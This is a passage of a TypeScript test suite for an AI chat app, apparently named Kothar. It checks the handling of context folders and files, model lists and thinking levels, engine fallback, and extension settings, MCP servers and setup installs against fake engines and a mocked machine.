    expect(() => t.handle({ type: 'context.folderMode', chatId: app.id, path: repo, mode: 'readOnly' })).toThrow('git folder')
  })

  it('gives a file that is not text by path with read access, never pasted, down to the subagents', async () => {
    const first = setup(textScript)
    const chat = createChat(first, { name: 'App' })
    const png = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex')
    const attachments = [
      { name: 'shot.png', mimeType: 'image/png', base64: png.toString('base64') },
      { name: 'notes.md', mimeType: 'text/markdown', base64: Buffer.from('NOTES').toString('base64') },
    ]
    first.handle({ type: 'chat.send', chatId: chat.id, text: '', attachments })
    await until(() => statusOf(first.core, chat.id) === 'idle')
    const sent = entriesOf(first.core, chat.id)[0]
    if (sent?.type !== 'user.message') throw new Error('no message')
    const [image, notes] = (sent.attachments ?? []).map((a) => a.path) as [string, string]
    add(first, chat.id, 'files', image)
    add(first, chat.id, 'files', notes)
    const { t, workerId } = reopenWithWorker(first, chat.id)

    expect(itemsOf(t, workerId).filter((item) => item.section === 'files')).toEqual([
      { section: 'files', path: image, from: chat.id, text: '', binary: true },
      { section: 'files', path: notes, from: chat.id, text: 'NOTES' },
    ])
    const byPath = `The file ${image} is not text, so it isn't pasted here. Open it with your tools when you need it.`
    const own = await sessionOf(t, chat.id)
    const before = t.calls.length
    await sessionOf(t, workerId)
    const worker = t.calls[before]!.options
    for (const options of [own, worker]) {
      const file = `<file path="${notes}">\nNOTES\n</file>`
      expect(withoutRules(options.instructions)).toBe([byPath, file].join('\n\n'))
      expect(options.readFiles).toEqual([image])
    }
    expect(worker).not.toHaveProperty('extraDirs')
  })

  it('adds and removes folders and files, checking each path, and tells the chat and the chats below it', () => {
    const first = setup(textScript)
    const chat = createChat(first, { name: 'App' })
    const { t, workerId } = reopenWithWorker(first, chat.id)
    const dir = realpathSync(tempDir())
    const file = fileWith('NOTES')
    let before = t.messages.length
    add(t, chat.id, 'folders', dir)
    const updated = { type: 'chat.updated', chat: expect.objectContaining({ folders: [dir] }) }
    expect(t.messages.slice(before)).toContainEqual(updated)
    expect(t.messages.slice(before).flatMap((m) => (m.type === 'chat.context' ? [m.chatId] : []))).toEqual([
      chat.id,
      workerId,
    ])
    add(t, chat.id, 'files', file)
    expect(chatOf(t.core, chat.id)).toMatchObject({ folders: [dir], files: [file] })
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8'))).toMatchObject({ folders: [dir], files: [file] })

    expect(() => add(t, chat.id, 'folders', file)).toThrow(/is a file, not a folder/)
    expect(() => add(t, chat.id, 'files', dir)).toThrow(/is a folder, not a file/)
    expect(() => add(t, chat.id, 'folders', join(dir, 'missing'))).toThrow(/doesn't exist/)
    // A name alone says how to write it, never that a path "must be absolute".
    expect(() => add(t, chat.id, 'folders', 'garden')).toThrow("Use the folder's full path, like ~/Documents/garden")
    expect(() => add(t, chat.id, 'files', 'notes.md')).toThrow("Use the file's full path, like ~/Documents/garden.md")
    expect(() => add(t, chat.id, 'folders', `${dir}/`)).toThrow(/already/)
    expect(() => add(t, chat.id, 'agents' as never, dir)).toThrow(/Only folders and files/)

    expect(() => add(t, workerId, 'folders', dir)).toThrow(/already/)

    t.handle({ type: 'context.remove', chatId: chat.id, section: 'folders', path: dir })
    expect(chatOf(t.core, chat.id)).toMatchObject({ folders: [], files: [file] })
    expect(() => t.handle({ type: 'context.remove', chatId: chat.id, section: 'folders', path: dir })).toThrow(
      /not one of this chat's folders/,
    )
    expect(() =>
      t.handle({ type: 'context.remove', chatId: workerId, section: 'files', path: file }),
    ).toThrow(/not one of this chat's files/)
    expect(existsSync(dir)).toBe(true)
  })

  it("leaves every item on: a chat's old switches and Settings' old defaults are dropped, and chat.json loses them", async () => {
    const garage = tempDir()
    writeFileSync(join(garage, 'settings.json'), JSON.stringify({ theme: 'dark', context: { agents: false, folders: false } }))
    const first = setup(textScript, garage)
    const repo = folderWith('REPO RULES')
    first.handle({ type: 'instructions.write', text: 'GLOBAL RULES' })
    const chat = createChat(first, { name: 'App', folders: [repo] })
    first.core.close()
    // A chat.json from before, with an item switched off.
    const saved = JSON.parse(readFileSync(chatFile(first, chat.id), 'utf8'))
    writeFileSync(chatFile(first, chat.id), JSON.stringify({ ...saved, context: { [repo]: false, [join(garage, 'AGENTS.md')]: false } }))

    const t = setup(textScript, garage)
    expect(itemsOf(t, chat.id).map((i) => [i.from, i.section])).toEqual([
      [GLOBAL_CONTEXT, 'agents'],
      [chat.id, 'folders'],
    ])
    expect(await instructionsOf(t, chat.id)).toBe('GLOBAL RULES\n\nREPO RULES')
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8'))).not.toHaveProperty('context')
    t.handle({ type: 'workFolder.set', path: join(garage, 'work') })
    expect(JSON.parse(readFileSync(join(garage, 'settings.json'), 'utf8'))).not.toHaveProperty('context')
    expect(() => t.handle({ type: 'context.set', chatId: chat.id, path: repo, enabled: false } as never)).toThrow()
  })

  it("never reads a chat's own AGENTS.md, and never writes one", async () => {
    const t = setup(textScript)
    const chat = createChat(t, { name: 'App' })
    writeFileSync(join(t.garage, 'chats', chat.id, 'AGENTS.md'), 'OLD SPACE RULES')
    expect(itemsOf(t, chat.id).map((i) => i.path)).toEqual([join(t.garage, 'AGENTS.md')])
    expect(await instructionsOf(t, chat.id)).not.toContain('OLD SPACE RULES')
    expect(() => t.handle({ type: 'context.write', chatId: chat.id, text: 'x' } as never)).toThrow()
    expect(readFileSync(join(t.garage, 'chats', chat.id, 'AGENTS.md'), 'utf8')).toBe('OLD SPACE RULES')
  })

  it('writes the global AGENTS.md, given to every chat with or without an extension chat', async () => {
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [])
    const global = join(t.garage, 'AGENTS.md')
    t.handle({ type: 'instructions.write', text: 'EVERY CHAT' })
    expect(readFileSync(global, 'utf8')).toBe('EVERY CHAT')
    expect(t.messages.at(-1)).toEqual({ type: 'context.file', path: global, text: 'EVERY CHAT' })
    const chat = createChat(t, { name: 'App' })
    expect(itemsOf(t, chat.id)[0]).toMatchObject({ path: global, from: GLOBAL_CONTEXT, text: 'EVERY CHAT' })
    expect(await instructionsOf(t, chat.id)).toBe('EVERY CHAT')
    expect(() => t.handle({ type: 'instructions.write' } as never)).toThrow(/text/)
  })

  it("never writes into a chat's folders, and keeps archived chats read-only", () => {
    const t = setup(textScript)
    const repo = folderWith('REPO RULES')
    const chat = createChat(t, { name: 'App', folders: [repo] })
    t.handle({ type: 'instructions.write', text: 'GLOBAL RULES' })
    expect(readFileSync(join(repo, 'AGENTS.md'), 'utf8')).toBe('REPO RULES')

    t.handle({ type: 'chat.create', name: 'Another' })
    t.handle({ type: 'chat.archive', chatId: chat.id, archived: true })
    expect(() => t.handle({ type: 'context.folderMode', chatId: chat.id, path: repo, mode: 'readOnly' })).toThrow(/archived/)
    expect(() => add(t, chat.id, 'files', fileWith('x'))).toThrow(/archived/)
    expect(() => t.handle({ type: 'context.remove', chatId: chat.id, section: 'folders', path: repo })).toThrow(
      /archived/,
    )
    expect(itemsOf(t, chat.id)).toHaveLength(2)
  })
})

describe('models', () => {
  const [newest, older] = FAKE_MODELS as [string, string]
  const { defaultModel, defaultThinking } = FAKE_DEFAULTS
  const settingsFile = (t: { garage: string }) => join(t.garage, 'settings.json')
  const sendAndWait = async (t: ReturnType<typeof setup>, chatId = 'main') => {
    t.handle({ type: 'chat.send', chatId, text: 'hi' })
    await until(() => settled(t.core, chatId))
    return t.calls.at(-1)!.options.model
  }

  const row = (model: string, thinking?: ThinkingLevel, engine = 'fake') => ({ engine, model, ...(thinking && { thinking }) })
  const seeded = { chat: [row(defaultModel, defaultThinking)], workers: [] }
  // An extension with a model list of its own, as Plan has.
  const planner: Extension = {
    id: 'planner',
    name: 'Planner',
    description: '',
    enabledByDefault: true,
    modelRoles: [{ id: 'planning', label: 'Planning', description: 'Plans.' }],
  }

  it('fills an empty Chat list from what the engine runs by default, once the engines are detected', async () => {
    const garage = tempDir()
    writeFileSync(join(garage, 'settings.json'), JSON.stringify({ theme: 'dark' }))
    const t = setup(textScript, garage)
    expect(t.core.modelLists()).toEqual({ chat: [], workers: [] })
    await t.core.refreshEngines()
    expect(t.core.modelLists()).toEqual(seeded)
    expect(t.messages).toContainEqual({ type: 'models.updated', lists: seeded })
    expect(JSON.parse(readFileSync(settingsFile(t), 'utf8'))).toMatchObject({ theme: 'dark', models: seeded })
    expect(await sendAndWait(t)).toBe(defaultModel)
    expect(t.calls.at(-1)!.options.thinking).toBe(defaultThinking)
  })

  it('saves one list per role in settings.json, tells every client and keeps it after a restart', async () => {
    const garage = tempDir()
    const t = setup(textScript, garage, TEST_STOP_GRACE_MS, [mainExtension, planner])
    await t.core.refreshEngines()
    const planning = [row(older, 'low'), row(newest, 'high')]
    t.handle({ type: 'models.setList', role: 'planning', models: [...planning, planning[0]!] })
    const lists = { ...seeded, planning }
    expect(t.messages.at(-1)).toEqual({ type: 'models.updated', lists })
    expect(JSON.parse(readFileSync(settingsFile(t), 'utf8')).models).toEqual(lists)

    expect(() => t.handle({ type: 'models.setList', role: 'nope', models: [] } as never)).toThrow(/role/)
    for (const models of ['x', [1], [newest], [{ model: newest }], [{ engine: 'fake', model: '' }], [row(newest, 'ultra' as never)]]) {
      expect(() => t.handle({ type: 'models.setList', role: 'chat', models } as never)).toThrow(/list of models/)
    }
    expect(() => t.handle({ type: 'models.setList', role: 'chat', models: [] })).toThrow(/Chat list needs/)
    t.core.close()
    expect(setup(textScript, garage, TEST_STOP_GRACE_MS, [mainExtension, planner]).core.modelLists()).toEqual(lists)
    // Without the extension that declares it, its list is kept, but can't be set.
    const without = setup(textScript, garage)
    expect(without.core.modelLists()).toEqual(lists)
    expect(() => without.handle({ type: 'models.setList', role: 'planning', models: [] })).toThrow(/Unknown model role/)
  })

  it("lists an extension's roles while it's on, and shows why a role was left out on the extension", async () => {
    const clash: Extension = { ...planner, id: 'clash', name: 'Clash', modelRoles: [{ id: 'planning', label: 'Mine' }] }
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [mainExtension, planner, clash])
    const info = (id: string) => t.core.extensions().find((e) => e.id === id)!
    expect(info('planner').modelRoles).toEqual([{ id: 'planning', label: 'Planning', description: 'Plans.' }])
    expect(info('clash').modelRoles).toBeUndefined()
    expect(info('clash').loadError).toBe('Model role "planning" was left out: Planner declares it')
    t.handle({ type: 'extension.setEnabled', extensionId: 'planner', enabled: false })
    expect(info('planner').modelRoles).toBeUndefined()
    expect(t.messages.findLast((m) => m.type === 'extension.updated')).toMatchObject({ extension: { id: 'planner', enabled: false } })
  })

  it('runs the next model in the list, on another engine, when the first one cannot run', async () => {
    const alpha = recording({ ...createFakeAdapter(textScript, 0), id: 'alpha' })
    const beta = recording({ ...createFakeAdapter(textScript, 0), id: 'beta' })
    const t = open(tempDir(), [alpha.adapter, beta.adapter], 'alpha', TEST_STOP_GRACE_MS, ['beta'])
    await t.core.refreshEngines()
    t.handle({ type: 'models.setList', role: 'chat', models: [row(newest, 'high', 'alpha'), row(older, 'low', 'beta')] })
    expect(chatOf(t.core, 'main')?.engine).toBe('beta')
    t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })
    await until(() => settled(t.core, 'main'))
    expect(beta.calls.at(-1)!.options).toMatchObject({ model: older, thinking: 'low' })

    t.messages.length = 0
    t.handle({ type: 'engine.setEnabled', engine: 'alpha', enabled: true })
    expect(chatOf(t.core, 'main')?.engine).toBe('alpha')
    // The core alone picks what runs, and tells the UI.
    expect(chatOf(t.core, 'main')?.run).toEqual({ engine: 'alpha', model: newest, thinking: 'high' })
    expect(t.messages.findLast((m) => m.type === 'chat.updated')).toMatchObject({ chat: { id: 'main', run: { engine: 'alpha' } } })
    t.handle({ type: 'chat.send', chatId: 'main', text: 'again' })
    await until(() => settled(t.core, 'main'))
    expect(alpha.calls.at(-1)!.options).toMatchObject({ model: newest, thinking: 'high' })
    expect(beta.calls).toHaveLength(1)
  })

  // A fake engine whose small model takes only low, and whose model "none" takes no thinking at all.
  const perModel = () => {
    const base = createFakeAdapter(textScript, 0)
    const detect = async (machine: Machine) => ({
      ...(await base.detect(machine)),
      models: [...FAKE_MODELS, 'none'],
      modelThinking: { [older]: ['low'], none: [] } as Record<string, ThinkingLevel[]>,
    })
    return setup({ ...base, detect })
  }

  it("snaps a level the model doesn't take to its nearest one, and gives a model without levels none", async () => {
    const t = perModel()
    await t.core.refreshEngines()
    expect(t.core.engines()[0]?.models).toContainEqual({ id: older, label: older, thinking: ['low'] })
    t.handle({ type: 'models.setList', role: 'chat', models: [row(older, 'max'), row('none', 'low')] })
    expect(t.core.modelLists().chat).toEqual([row(older, 'low'), row('none')])
    expect(await sendAndWait(t)).toBe(older)
    expect(t.calls.at(-1)!.options.thinking).toBe('low')
    expect(() => t.handle({ type: 'chat.setModel', chatId: 'main', thinking: 'high' })).toThrow(
      /Model "fake-small" offers no thinking level "high"/,
    )
    t.handle({ type: 'models.setList', role: 'chat', models: [row('none', 'low')] })
    expect(await sendAndWait(t)).toBe('none')
    expect(t.calls.at(-1)!.options).not.toHaveProperty('thinking')
  })

  it('snaps to the nearest level, the cheaper one on a tie, and to none when the model takes none', () => {
    expect(snapLevel('xhigh', ['low', 'medium', 'high', 'max'])).toBe('high')
    expect(snapLevel('off', ['low', 'medium'])).toBe('low')
    expect(snapLevel('max', ['low', 'medium', 'high'])).toBe('high')
    expect(snapLevel('medium', ['off', 'max'])).toBe('off')
    expect(snapLevel('medium', [])).toBeUndefined()
  })

  it("runs a role's list, else the Chat list while the role's own is empty", async () => {
    const t = setup(textScript)
    await t.core.refreshEngines()
    let plannerOn = true
    let planning: ReturnType<typeof row>[] = []
    const runs = (role: 'planning' | 'workers') => {
      const settings = { engines: {}, models: { ...t.core.modelLists(), planning } }
      const roles = openModelRoles([planner], () => plannerOn)
      const options = { settings, save: () => {}, engines: t.core.engines, defaultEngine: 'fake', broadcast: () => {}, roles }
      return openModels(options).runOf({ engine: 'fake', role })
    }
    expect(runs('workers')).toMatchObject({ model: defaultModel, thinking: defaultThinking })
    expect(runs('planning')).toMatchObject({ model: defaultModel })
    planning = [row(newest, 'low')]
    expect(runs('planning')).toMatchObject({ model: newest, thinking: 'low' })
    expect(runs('workers')).toMatchObject({ model: defaultModel })
    // With the extension that declares the role off, a chat on it runs the Chat list.
    plannerOn = false
    expect(runs('planning')).toMatchObject({ model: defaultModel })
  })

  it("runs at the row's level unless the chat picked its own, and picking the row's level follows it again", async () => {
    const t = setup(textScript)
    await t.core.refreshEngines()
    t.handle({ type: 'models.setList', role: 'chat', models: [row(newest, 'low')] })
    expect(await sendAndWait(t)).toBe(newest)
    expect(t.calls.at(-1)!.options.thinking).toBe('low')
    t.handle({ type: 'chat.setModel', chatId: 'main', thinking: 'high' })
    expect(chatOf(t.core, 'main')?.thinking).toBe('high')
    await sendAndWait(t)
    expect(t.calls.at(-1)!.options.thinking).toBe('high')
    t.handle({ type: 'chat.setModel', chatId: 'main', thinking: 'low' })
    expect(chatOf(t.core, 'main')?.thinking).toBeUndefined()
    expect(() => t.handle({ type: 'chat.setModel', chatId: 'main', thinking: 'ultra' as never })).toThrow(/Unknown thinking/)
  })

  it("keeps a chat's own pick over the list, and refuses to send while that pick can't run", async () => {
    const t = setup(textScript)
    await t.core.refreshEngines()
    t.handle({ type: 'models.setList', role: 'chat', models: [row(older, 'low')] })
    t.handle({ type: 'chat.setModel', chatId: 'main', engine: 'fake', model: newest })
    expect(await sendAndWait(t)).toBe(newest)
    // Its own model runs at the level the list gives it there, else the engine's default.
    expect(t.calls.at(-1)!.options.thinking).toBe(defaultThinking)

    const chatFile = join(t.garage, 'chats', 'main', 'chat.json')
    // Quit first: a running Kothar's own save of the turn's end may still be on its way.
    await t.core.close()
    writeFileSync(chatFile, JSON.stringify({ ...JSON.parse(readFileSync(chatFile, 'utf8')), model: 'opus' }))
    const reopened = setup(textScript, t.garage)
    await reopened.core.refreshEngines()
    expect(() => reopened.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })).toThrow(/no longer offers "opus"/)
    reopened.handle({ type: 'chat.setModel', chatId: 'main' })
    expect(await sendAndWait(reopened)).toBe(older)
  })

  it('says which list has nothing that can run', async () => {
    const t = setup(textScript)
    await t.core.refreshEngines()
    t.handle({ type: 'models.setList', role: 'chat', models: [row('gone', 'low')] })
    expect(() => t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })).toThrow(/Nothing in the Chat model list/)
  })

  it('follows the list again when the chat picks the model the list would run anyway', async () => {
    const t = setup(textScript)
    await t.core.refreshEngines()
    const saved = () => JSON.parse(readFileSync(join(t.garage, 'chats', 'main', 'chat.json'), 'utf8'))
    t.handle({ type: 'chat.setModel', chatId: 'main', engine: 'fake', model: otherModel, thinking: otherThinking })
    expect(saved()).toMatchObject({ model: otherModel, thinking: otherThinking })
    t.handle({ type: 'chat.setModel', chatId: 'main', engine: 'fake', model: defaultModel, thinking: defaultThinking })
    expect(saved()).not.toHaveProperty('model')
    expect(saved()).not.toHaveProperty('thinking')

    t.handle({ type: 'models.setList', role: 'chat', models: [row(otherModel, 'low')] })
    t.handle({ type: 'chat.setModel', chatId: 'main', engine: 'fake', model: defaultModel })
    expect(chatOf(t.core, 'main')?.model).toBe(defaultModel)
    t.handle({ type: 'chat.setModel', chatId: 'main', engine: 'fake', model: otherModel })
    expect(chatOf(t.core, 'main')?.model).toBeUndefined()
  })
})

describe('extensions', () => {
  const tester: Extension = {
    id: 'tester',
    name: 'Tester',
    description: 'For tests',
    enabledByDefault: true,
    settings: [
      {
        key: 'size',
        label: 'Size',
        type: 'select',
        options: [
          { value: 768, label: 'Small' },
          { value: 'full', label: 'Full' },
        ],
        default: 768,
      },
      { key: 'count', label: 'Count', type: 'number', default: 2, min: -1, max: 10, integer: true },
      { key: 'loud', label: 'Loud', type: 'boolean', default: false },
      { key: 'notes', label: 'Notes', type: 'text', default: 'Be brief.', rows: 3 },
    ],
  }
  const defaultsOf = (extension: Extension) => Object.fromEntries((extension.settings ?? []).map((s) => [s.key, s.default]))
  const infoOf = (extension: Extension, enabled: boolean, values = defaultsOf(extension)) => {
    const { id, name, description, settings = [] } = extension
    return { id, name, description, enabled, settings, values, uses: usesOf(extension) }
  }
  const savedExtensions = (garage: string) => JSON.parse(readFileSync(join(garage, 'settings.json'), 'utf8')).extensions

  it('lists every extension with its switch and declared defaults; subagents are the core’s, not one of them', () => {
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [tester])
    expect(t.core.extensions()).toEqual([infoOf(tester, true)])
  })

  it('saves switches and values flat in settings.json, broadcasts each and keeps them across a restart', () => {
    const garage = tempDir()
    writeFileSync(join(garage, 'settings.json'), JSON.stringify({ theme: 'dark' }))
    const t = setup(textScript, garage, TEST_STOP_GRACE_MS, [tester])
    t.handle({ type: 'extension.setEnabled', extensionId: 'tester', enabled: false })
    expect(t.messages.at(-1)).toEqual({ type: 'extension.updated', extension: infoOf(tester, false) })
    t.handle({ type: 'extension.setValue', extensionId: 'tester', key: 'size', value: 'full' })
    t.handle({ type: 'extension.setValue', extensionId: 'tester', key: 'count', value: -1 })
    t.handle({ type: 'extension.setValue', extensionId: 'tester', key: 'loud', value: true })
    t.handle({ type: 'extension.setValue', extensionId: 'tester', key: 'notes', value: 'Be thorough.\nCite files.' })
    const values = { size: 'full', count: -1, loud: true, notes: 'Be thorough.\nCite files.' }
    expect(t.messages.at(-1)).toEqual({ type: 'extension.updated', extension: infoOf(tester, false, values) })
    expect(JSON.parse(readFileSync(join(garage, 'settings.json'), 'utf8'))).toMatchObject({
      theme: 'dark',
      extensions: { tester: { enabled: false, ...values } },
    })
    t.core.close()
    expect(setup(textScript, garage, TEST_STOP_GRACE_MS, [tester]).core.extensions()[0]).toEqual(
      infoOf(tester, false, values),
    )
  })

  it('refuses a value its declaration rules out, an unknown extension or key, and the reserved key', () => {
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [tester])
    const set = (key: string, value: unknown) => () =>
      t.handle({ type: 'extension.setValue', extensionId: 'tester', key, value } as never)
    expect(set('size', '768')).toThrow('Size must be one of: Small, Full')
    expect(set('count', 1.5)).toThrow('Count must be a whole number')
    expect(set('count', -2)).toThrow('Count must be at least -1')
    expect(set('count', 11)).toThrow('Count must be at most 10')
    expect(set('count', '3')).toThrow('Count must be a number')
    expect(set('loud', 'yes')).toThrow('Loud must be on or off')
    expect(set('notes', 3)).toThrow('Notes must be text')
    expect(set('nope', 1)).toThrow('Tester has no setting "nope"')
    expect(set('enabled', false)).toThrow('Tester has no setting "enabled"')
    expect(() => t.handle({ type: 'extension.setEnabled', extensionId: 'nope', enabled: true })).toThrow('Unknown extension "nope"')
    expect(() => t.handle({ type: 'extension.setValue', extensionId: 'nope', key: 'x', value: 1 })).toThrow('Unknown extension "nope"')
    expect(t.core.extensions()[0]).toEqual(infoOf(tester, true))
    expect(existsSync(join(t.garage, 'settings.json')) && savedExtensions(t.garage)).toBeFalsy()
  })

  it('falls back to the declared default for a saved value its declaration rules out', () => {
    const garage = tempDir()
    const saved = { tester: { enabled: 'yes', size: 1024, count: 4, loud: 'no', notes: 7 } }
    writeFileSync(join(garage, 'settings.json'), JSON.stringify({ extensions: saved }))
    const t = setup(textScript, garage, TEST_STOP_GRACE_MS, [tester])
    expect(t.core.extensions()[0]).toEqual(infoOf(tester, true, { ...defaultsOf(tester), count: 4 }))
  })

  it('takes a blank text value as its default, so saving one resets it', () => {
    const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [tester])
    t.handle({ type: 'extension.setValue', extensionId: 'tester', key: 'notes', value: 'Custom' })
    expect(t.core.extensions()[0]?.values.notes).toBe('Custom')
    t.handle({ type: 'extension.setValue', extensionId: 'tester', key: 'notes', value: ' \n' })
    expect(t.messages.at(-1)).toEqual({ type: 'extension.updated', extension: infoOf(tester, true) })
  })

  it("lists an extension that didn't load, off with why, and won't turn it on or change its saved switch", () => {
    const garage = tempDir()
    writeFileSync(join(garage, 'settings.json'), JSON.stringify({ extensions: { broken: { enabled: true } } }))
    const loadError = "@playwright/mcp isn't installed."
    const core = openCore({
      garage,
      adapters: [createFakeAdapter()],
      defaultEngine: 'fake',
      machine: sandboxingMachine,
      extensions: [tester],
      brokenExtensions: [{ id: 'broken', loadError }],
    })
    cores.push(core)
    expect(core.extensions()).toEqual([
      infoOf(tester, true),
      { id: 'broken', name: 'broken', description: '', enabled: false, settings: [], values: {}, loadError },
    ])
    expect(() => core.handle({ type: 'extension.setEnabled', extensionId: 'broken', enabled: true }, () => {})).toThrow(loadError)
    expect(savedExtensions(garage).broken).toEqual({ enabled: true })
  })

  it('refuses two extensions with one id', () => {
    expect(() => setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [tester, { ...tester, name: 'Again' }])).toThrow(
      'Two extensions have the id "tester"',
    )
  })

  describe('MCP servers', () => {
    const sessions: ExtensionSession[] = []
    const web: Extension = {
      id: 'web',
      name: 'Web',
      description: '',
      enabledByDefault: true,
      settings: [{ key: 'ask', label: 'Ask', type: 'boolean', default: false }],
      mcpServers(session) {
        sessions.push(session)
        return [{ name: 'web', command: 'web-mcp', args: [session.workDir], allowTools: !session.values.ask }]
      },
    }
    const takesMcp: Adapter = { ...createFakeAdapter(textScript, 0), kotharMcp: true }
    const turn = async (t: ReturnType<typeof setup>, chatId: string) => {
      t.handle({ type: 'chat.send', chatId, text: 'Hi' })
      await until(() => statusOf(t.core, chatId) === 'idle')
      return t.calls.at(-1)!.options
    }
    beforeEach(() => sessions.splice(0))

    it("gives each session the servers of extensions that are on, from its chat, work folder and extension's values", async () => {
      const t = setup(takesMcp, tempDir(), TEST_STOP_GRACE_MS, [web])
      const chat = createChat(t, { name: 'Space' })
      const workDir = join(t.garage, 'work', chat.id)
      const server = { name: 'web', command: 'web-mcp', args: [workDir] }
      expect((await turn(t, chat.id)).mcpServers).toEqual([{ ...server, allowTools: true }])
      expect(sessions).toEqual([
        { chat: { id: chat.id, name: 'Space', engine: 'fake' }, workDir, sandboxed: true, values: { ask: false } },
      ])
      t.handle({ type: 'extension.setValue', extensionId: 'web', key: 'ask', value: true })
      t.handle({ type: 'chat.setPermission', chatId: chat.id, name: 'editAnywhere', enabled: true })
      expect((await turn(t, chat.id)).mcpServers).toEqual([{ ...server, allowTools: false }])
      expect(sessions.at(-1)?.sandboxed).toBe(false)
      t.handle({ type: 'extension.setEnabled', extensionId: 'web', enabled: false })
      expect((await turn(t, chat.id)).mcpServers).toBeUndefined()
    })

    it('gives none to an engine that takes no MCP servers', async () => {
      const t = setup(textScript, tempDir(), TEST_STOP_GRACE_MS, [web])
      expect((await turn(t, createChat(t).id)).mcpServers).toBeUndefined()
      expect(sessions).toEqual([])
    })

    it("ends the turn when two servers share a name, Kothar's included", async () => {
      const named = (id: string, name: string): Extension => ({ ...web, id, mcpServers: () => [{ name, command: name }] })
      for (const [name, extensions] of [
        ['web', [web, named('again', 'web')]],
        ['kothar', [named('kothar', 'kothar')]],
      ] as const) {
        const t = setup(takesMcp, tempDir(), TEST_STOP_GRACE_MS, [...extensions])
        const chat = createChat(t)
        t.handle({ type: 'chat.send', chatId: chat.id, text: 'Hi' })
        expect(entriesOf(t.core, chat.id).at(-1)).toMatchObject({
          type: 'turn.completed',
          error: `Two MCP servers are named "${name}"`,
        })
        expect(t.calls).toEqual([])
      }
    })
  })

  describe('setup', () => {
    const description = 'Downloads the tool.'
    const tool: Extension = {
      id: 'tool',
      name: 'Tool',
      description: '',
      enabledByDefault: true,
      mcpServers: () => [{ name: 'tool', command: 'tool-mcp' }],
      setup: {
        description,
        async check(run) {
          const { code } = await run('check', [])
          return { ready: code === 0, message: code === 0 ? 'Tool installed' : 'Tool not installed' }
        },
        async install(run, report) {
          const onStdout = (chunk: string) =>
            report({ text: `Got ${chunk.trim()}`, progress: parseInt(chunk) / 100 })
          const { code, stderr } = await run('install', ['--all'], { timeoutMs: 1000, onStdout })
          if (code !== 0) throw new Error(stderr)
        },
      },
    }

    function start() {
      const state = { installed: false, finish: (_code: number | null, _stderr?: string) => {} }
      const runs: { command: string; args: string[]; options: Parameters<Machine['run']>[2] }[] = []
      const machine: Machine = {
        ...sandboxingMachine,
        async run(command, args, options) {
          runs.push({ command, args, options })
          if (command === 'check') return { code: state.installed ? 0 : 1, stdout: '', stderr: '' }
          options.onStdout?.('10%\n')
          options.onStdout?.('60%\n')
          return new Promise((resolve) => {
            state.finish = (code, stderr = '') => {
              if (code === 0) state.installed = true
              resolve({ code, stdout: '', stderr })
            }
            options.signal?.addEventListener('abort', () => state.finish(null, 'killed'))
          })
        },
      }
      const { adapter, calls } = recording({ ...createFakeAdapter(textScript, 0), kotharMcp: true })
      const t = open(tempDir(), [adapter], adapter.id, TEST_STOP_GRACE_MS, [adapter.id], [tool], machine)
      const setupOf = () => t.core.extensions()[0]!.setup!
      const turn = async () => {
        const chat = createChat(t)
        t.handle({ type: 'chat.send', chatId: chat.id, text: 'Hi' })
        await until(() => statusOf(t.core, chat.id) === 'idle')
        return calls.at(-1)!.options
      }
      return { ...t, state, runs, setupOf, turn }
    }

    it('checks each extension that is on at start, then installs it with progress and checks again', async () => {
      const t = start()
      expect(t.setupOf()).toEqual({ description, status: 'checking' })
      await until(() => t.setupOf().status === 'missing')
      expect(t.setupOf()).toEqual({ description, status: 'missing', message: 'Tool not installed' })
      expect(t.runs[0]).toMatchObject({ command: 'check', args: [], options: { cwd: '/' } })

      t.handle({ type: 'extension.install', extensionId: 'tool' })
      const progress = t.messages.flatMap((m) => (m.type === 'extension.updated' ? [m.extension.setup?.progress] : []))
      expect(progress).toEqual([undefined, undefined, 0.1, 0.6])
      const installing = { status: 'installing', message: 'Tool not installed', progressText: 'Got 60%', progress: 0.6 }
      expect(t.setupOf()).toEqual({ description, ...installing })
      const install = t.runs.at(-1)!
      expect(install).toMatchObject({ command: 'install', args: ['--all'], options: { cwd: '/', timeoutMs: 1000 } })
      expect(install.options).not.toHaveProperty('sandbox')
      expect(() => t.handle({ type: 'extension.install', extensionId: 'tool' })).toThrow('Tool is already installing')

      t.state.finish(0)
      await until(() => t.setupOf().status === 'ready')
      expect(t.setupOf()).toEqual({ description, status: 'ready', message: 'Tool installed' })
      expect(() => t.handle({ type: 'extension.install', extensionId: 'tool' })).toThrow('Tool is already installed')
    })

    it('stops an install on cancel, and shows why one failed', async () => {
      const t = start()
      await until(() => t.setupOf().status === 'missing')
      t.handle({ type: 'extension.cancelInstall', extensionId: 'tool' })
      t.handle({ type: 'extension.install', extensionId: 'tool' })
      t.handle({ type: 'extension.cancelInstall', extensionId: 'tool' })
      expect(t.runs.at(-1)!.options.signal?.aborted).toBe(true)
      await until(() => t.setupOf().status === 'missing')
      expect(t.setupOf()).toEqual({ description, status: 'missing', message: 'Tool not installed' })

      t.handle({ type: 'extension.install', extensionId: 'tool' })
      t.state.finish(1, 'Disk full')
      await until(() => t.setupOf().status === 'missing')
      expect(t.setupOf()).toEqual({ description, status: 'missing', message: 'Tool not installed', error: 'Disk full' })
    })

    it("offers an extension's MCP servers only once it is set up, and checks again when it is turned on", async () => {
      const t = start()
      await until(() => t.setupOf().status === 'missing')
      expect((await t.turn()).mcpServers).toBeUndefined()
      t.state.installed = true
      t.handle({ type: 'extension.setEnabled', extensionId: 'tool', enabled: false })
      t.handle({ type: 'extension.setEnabled', extensionId: 'tool', enabled: true })
      expect(t.setupOf().status).toBe('checking')
      await until(() => t.setupOf().status === 'ready')
      expect((await t.turn()).mcpServers).toEqual([{ name: 'tool', command: 'tool-mcp' }])
    })

    it('checks an extension that is off once it is turned on, and refuses to install one with no setup', async () => {
      const garage = tempDir()
      writeFileSync(join(garage, 'settings.json'), JSON.stringify({ extensions: { tool: { enabled: false } } }))
